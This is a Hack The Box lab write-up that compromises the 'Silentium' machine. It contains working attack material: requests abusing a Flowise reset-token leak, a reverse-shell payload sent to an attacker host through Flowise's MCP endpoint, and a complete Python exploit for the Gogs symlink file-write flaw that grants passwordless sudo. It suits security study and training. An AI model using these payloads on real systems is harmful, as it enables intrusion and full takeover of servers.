# HackTheBox — Silentium Write-Up
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Silentium  
**Operating System:** Linux  
**Initial Access:** Flowise AI password-reset token disclosure  
**Remote Code Execution:** Flowise Custom MCP insecure code evaluation  
**Privilege Escalation:** Gogs Arbitrary File Write — CVE-2025-8110

---

## 1. Reconnaissance and Service Enumeration

The first step was to identify the services exposed by the target machine. An Nmap scan revealed an SSH service and an Nginx web server.

**Attacker machine:**

```bash
iamwhoiam@stp369:~$ nmap -sC -sV <TARGET_IP>
```

The web application redirected requests to `silentium.htb`, so I added the hostname to the local hosts file.

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> silentium.htb" | sudo tee -a /etc/hosts
```

### Virtual Host Enumeration

I used Gobuster to search for additional virtual hosts associated with the main domain.

```bash
iamwhoiam@stp369:~$ gobuster vhost -u http://silentium.htb \
-w /usr/share/wordlists/dirb/common.txt --append-domain
```

The scan identified another hostname:

```text
staging.silentium.htb
```

I added this hostname to `/etc/hosts` as well:

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> staging.silentium.htb" | sudo tee -a /etc/hosts
```

Visiting the staging subdomain revealed a Flowise AI installation running version **3.0.5**.

---

## 2. Initial Access — Flowise Password Reset Token Disclosure

The Flowise instance was affected by **CVE-2025-58434**, an unauthenticated password-reset vulnerability that exposed a temporary reset token through the API response.

### Step 1: Obtaining the Reset Token

I sent a POST request to the password recovery endpoint using the email address associated with the account.

**Attacker machine:**

```bash
iamwhoiam@stp369:~$ curl -X POST http://staging.silentium.htb/api/v1/account/forgot-password \
-H "Content-Type: application/json" \
-d '{"user": {"email": "ben@silentium.htb"}}'
```

The response contained account information, including the temporary password-reset token (`tempToken`).

### Step 2: Resetting the Password

My first attempt to reset the password resulted in a `500 Internal Server Error`. Further investigation suggested that the reset token expired quickly and that the API expected the password fields directly in the JSON body rather than inside a nested `user` object.

I requested a new token and immediately submitted another request using the expected payload structure.

```bash
iamwhoiam@stp369:~$ curl -X POST http://staging.silentium.htb/api/v1/account/reset-password \
-H "Content-Type: application/json" \
-d '{
  "tempToken": "<FRESH_LEAKED_TOKEN>",
  "password": "<NEW_PASSWORD>",
  "confirmPassword": "<NEW_PASSWORD>"
}'
```

After the password was changed successfully, I used the recovered account credentials to access the Flowise dashboard.

**Credentials:**

```text
Email:    <EMAIL>
Password: <PASSWORD>
```

---

## 3. Getting Remote Code Execution Through Flowise MCP

After logging in, I examined the available Flowise functionality and focused on its Model Context Protocol (MCP) integration.

The Custom MCP node-load functionality exposed an insecure code-evaluation issue. The vulnerable endpoint was:

```text
/api/v1/node-load-method/customMCP
```

The application processed the `mcpServerConfig` parameter in the Node.js environment without sufficient isolation. This made it possible to execute JavaScript through a crafted configuration value.

### Step 1: Preparing the Reverse Shell

First, I started a Netcat listener on my attacking machine.

```bash
iamwhoiam@stp369:~$ nc -lvnp <PORT>
```

### Step 2: Creating the Payload

I prepared a JSON file named `payload.json`. The payload used an Immediately Invoked Function Expression (IIFE) to load Node.js's `child_process` module and execute a reverse-shell command.

**payload.json**

```json
{
  "loadMethod": "listActions",
  "inputs": {
    "mcpServerConfig": "({x:(function(){const cp=process.mainModule.require('child_process');cp.exec('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <ATTACKER_IP> <PORT> >/tmp/f');return 1;})()} )"
  }
}
```

### Step 3: Sending the Payload

The request required authentication. I used the API key available from the Flowise dashboard and submitted the JSON file to the vulnerable endpoint.

```bash
iamwhoiam@stp369:~$ curl -X POST http://staging.silentium.htb/api/v1/node-load-method/customMCP \
-H "Authorization: Bearer <YOUR_API_KEY>" \
-H "Content-Type: application/json" \
-d @payload.json
```

The backend evaluated the supplied configuration, causing the reverse-shell command to execute.

The connection arrived at my Netcat listener, providing shell access inside the Flowise Docker container as the `node` user.

---

## 4. Moving from the Container to the Host

Since the initial shell was inside a Docker container, I needed to identify a way to access the underlying host.

I started by checking the container's environment variables.

```bash
node@<CONTAINER>:$ env
```

During enumeration, I discovered sensitive configuration information, including credentials associated with the local host account `ben`.

The recovered password was:

```text
<USER_PASSWORD>
```

Because SSH was exposed on the target, I used these credentials to connect to the main machine.

**Attacker machine:**

```bash
iamwhoiam@stp369:~$ ssh ben@silentium.htb
```

After logging in, I retrieved the user flag.

**Target machine:**

```bash
ben@silentium:~$ cat /home/ben/user.txt
```

---

## 5. Privilege Escalation — Gogs CVE-2025-8110

With access as `ben`, I began checking the running processes and locally available services.

```bash
ben@silentium:~$ ps aux | grep gogs
```

The enumeration revealed a locally running Gogs instance accessible through ports `3000` and `3001`. More importantly, the Gogs web process was running with root privileges.

The installed version was affected by **CVE-2025-8110**, an arbitrary file-write vulnerability involving symbolic-link handling.

The general exploitation technique involved:

1. Creating a repository in Gogs.
2. Adding a symbolic link that points to a file outside the repository.
3. Pushing the repository to the Gogs server.
4. Updating the linked file through the Gogs API.

Because the Gogs process ran as root, the file modification could affect privileged files on the host.

### Step 1: Forwarding the Gogs Port

The Gogs service was only accessible locally on the target. I used SSH local port forwarding to access it from my attacking machine.

```bash
iamwhoiam@stp369:~$ ssh -L 8080:127.0.0.1:3000 ben@silentium.htb
```

I could now access the Gogs interface through:

```text
http://127.0.0.1:8080
```

---

## 6. Exploiting Gogs Manually Through the Web Interface

The vulnerability could be triggered manually using the Gogs web interface and API.

### Step 1: Create an Account

I opened the forwarded Gogs page and registered a new account.

```text
Username: <USERNAME>
Password: <PASSWORD>
```

### Step 2: Generate an API Token

After logging in:

1. Open **User Settings**.
2. Navigate to **Applications**.
3. Generate a new application token.
4. Save the generated token for API authentication.

### Step 3: Create a Repository

I created a new repository and initialized it.

### Step 4: Clone the Repository

From my attacking machine, I cloned the newly created repository.

```bash
iamwhoiam@stp369:~$ git clone http://127.0.0.1:8080/<USERNAME>/<REPO>.git
```

Then I entered the repository directory.

```bash
iamwhoiam@stp369:~$ cd <REPO>
```

### Step 5: Add a Symbolic Link

I created a symbolic link pointing to the sudoers configuration file for `ben`.

```bash
iamwhoiam@stp369:~/REPO$ ln -s /etc/sudoers.d/ben malicious_link
```

I added the link to Git, committed the change, and pushed it to the remote repository.

```bash
iamwhoiam@stp369:~/REPO$ git add malicious_link
iamwhoiam@stp369:~/REPO$ git commit -m "Add symbolic link"
iamwhoiam@stp369:~/REPO$ git push
```

### Step 6: Trigger the Arbitrary File Write

The final step was to send a PUT request to the repository contents API.

By updating the content associated with `malicious_link`, the vulnerable Gogs implementation followed the symbolic link and wrote to the target file.

The intended sudoers entry was:

```text
ben ALL=(ALL) NOPASSWD: ALL
```

This allowed the `ben` account to execute commands through `sudo` without entering a password.

---

## 7. Automating the Gogs Exploitation

Instead of performing each operation manually, I used a Python script to automate the exploitation process.

The script handled:

- Authentication to Gogs.
- CSRF token extraction.
- Application token generation.
- Repository creation.
- Cloning the repository.
- Creating and pushing the symbolic link.
- Sending the API request containing the modified file content.

### Python Exploit — `new_exploit.py`

```python
#!/usr/bin/env python3

import argparse
import requests
import os
import subprocess
import urllib3
import base64
from urllib.parse import urlparse
from bs4 import BeautifulSoup

urllib3.disable_warnings(
    urllib3.exceptions.InsecureRequestWarning
)


def login(session, base_url, username, password):
    login_url = f"{base_url}/user/login"

    resp = session.get(login_url)
    soup = BeautifulSoup(resp.text, "html.parser")

    csrf = soup.select_one(
        "input[name=_csrf]"
    ).get("value")

    login_data = {
        "_csrf": csrf,
        "user_name": username,
        "password": password
    }

    session.post(
        login_url,
        data=login_data,
        allow_redirects=True
    )


def get_application_token(session, base_url):
    settings_url = (
        f"{base_url}/user/settings/applications"
    )

    get_resp = session.get(settings_url)
    soup = BeautifulSoup(get_resp.text, "html.parser")

    csrf = soup.select_one(
        "input[name=_csrf]"
    ).get("value")

    data = {
        "_csrf": csrf,
        "name": os.urandom(8).hex()
    }

    resp = session.post(
        settings_url,
        data=data
    )

    soup = BeautifulSoup(resp.text, "html.parser")

    return soup.find(
        "div",
        class_="ui info message"
    ).find("p").text.strip()


def create_malicious_repo(
    session,
    base_url,
    token
):
    api = f"{base_url}/api/v1/user/repos"

    repo_name = os.urandom(6).hex()

    data = {
        "name": repo_name,
        "auto_init": True,
        "ssh": True
    }

    session.headers.update({
        "Authorization": f"token {token}"
    })

    session.post(api, json=data)

    return repo_name


def upload_malicious_symlink(
    base_url,
    username,
    password,
    repo_name
):
    repo_dir = f"/tmp/{repo_name}"

    parsed = urlparse(base_url)

    clone_url = (
        f"{parsed.scheme}://{username}:{password}"
        f"@{parsed.netloc}/{username}/{repo_name}.git"
    )

    subprocess.run(
        ["git", "clone", clone_url, repo_dir],
        check=True
    )

    os.symlink(
        "/etc/sudoers.d/ben",
        os.path.join(repo_dir, "malicious_link")
    )

    subprocess.run(
        ["git", "add", "malicious_link"],
        cwd=repo_dir,
        check=True
    )

    subprocess.run(
        ["git", "commit", "-m", "Poison"],
        cwd=repo_dir,
        check=True
    )

    subprocess.run(
        ["git", "push", "origin", "master"],
        cwd=repo_dir,
        check=True
    )

    return repo_dir


def exploit(
    session,
    base_url,
    token,
    username,
    repo_name,
    payload
):
    api = (
        f"{base_url}/api/v1/repos/"
        f"{username}/{repo_name}/contents/malicious_link"
    )

    data = {
        "message": "Exploit CVE-2025-8110",
        "content": base64.b64encode(
            payload.encode()
        ).decode()
    }

    session.put(api, json=data)


def main():
    parser = argparse.ArgumentParser()

    parser.add_argument(
        "-u",
        "--url",
        required=True
    )

    args = parser.parse_args()

    username = "<USERNAME>"
    password = "<PASSWORD>"

    payload = "ben ALL=(ALL) NOPASSWD: ALL\n"

    session = requests.Session()

    login(
        session,
        args.url,
        username,
        password
    )

    token = get_application_token(
        session,
        args.url
    )

    repo_name = create_malicious_repo(
        session,
        args.url,
        token
    )

    repo_dir = upload_malicious_symlink(
        args.url,
        username,
        password,
        repo_name
    )

    exploit(
        session,
        args.url,
        token,
        username,
        repo_name,
        payload
    )


if __name__ == "__main__":
    main()
```

### Running the Script

I executed the script from my attacking machine, providing the forwarded Gogs URL.

```bash
iamwhoiam@stp369:~$ python3 new_exploit.py -u http://127.0.0.1:8080
```

The script automated the repository creation and file-write steps.

---

## 8. Root Access

After the exploit completed, I returned to the SSH session running as `ben` and checked whether the sudoers modification had taken effect.

```bash
ben@silentium:~$ sudo id
```

The command returned:

```text
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed that the `ben` account could execute commands with root privileges.

Finally, I retrieved the root flag.

```bash
ben@silentium:~$ sudo cat /root/root.txt
```
![](images/2.png)
---

## 9. Attack Chain Summary

| Stage | Technique |
|---|---|
| Enumeration | Nmap and virtual host discovery |
| Discovery | Staging Flowise AI instance |
| Initial access | CVE-2025-58434 password-reset token disclosure |
| Remote code execution | Flowise Custom MCP insecure code evaluation |
| Container access | Reverse shell as `node` |
| Host access | Credentials recovered from container environment |
| User access | SSH login as `ben` |
| Privilege escalation | Gogs CVE-2025-8110 arbitrary file write |
| Root access | Sudoers configuration modification |

## 10. Key Takeaways

- Virtual host enumeration can reveal applications that are not accessible through the main domain.
- Password-reset APIs should never expose temporary authentication tokens in their responses.
- User-controlled configuration values must not be evaluated as executable code.
- Secrets stored in container environment variables can expose credentials and enable movement to the host.
- Services running with root privileges can turn application-level vulnerabilities into full system compromise.
- Symbolic-link handling must be carefully validated when applications perform file operations.
- Privileged configuration files such as sudoers entries require strict access controls and input validation.

**Disclaimer:** This write-up is intended for educational purposes and authorized CTF environments such as Hack The Box. Do not test these techniques against systems without explicit permission.
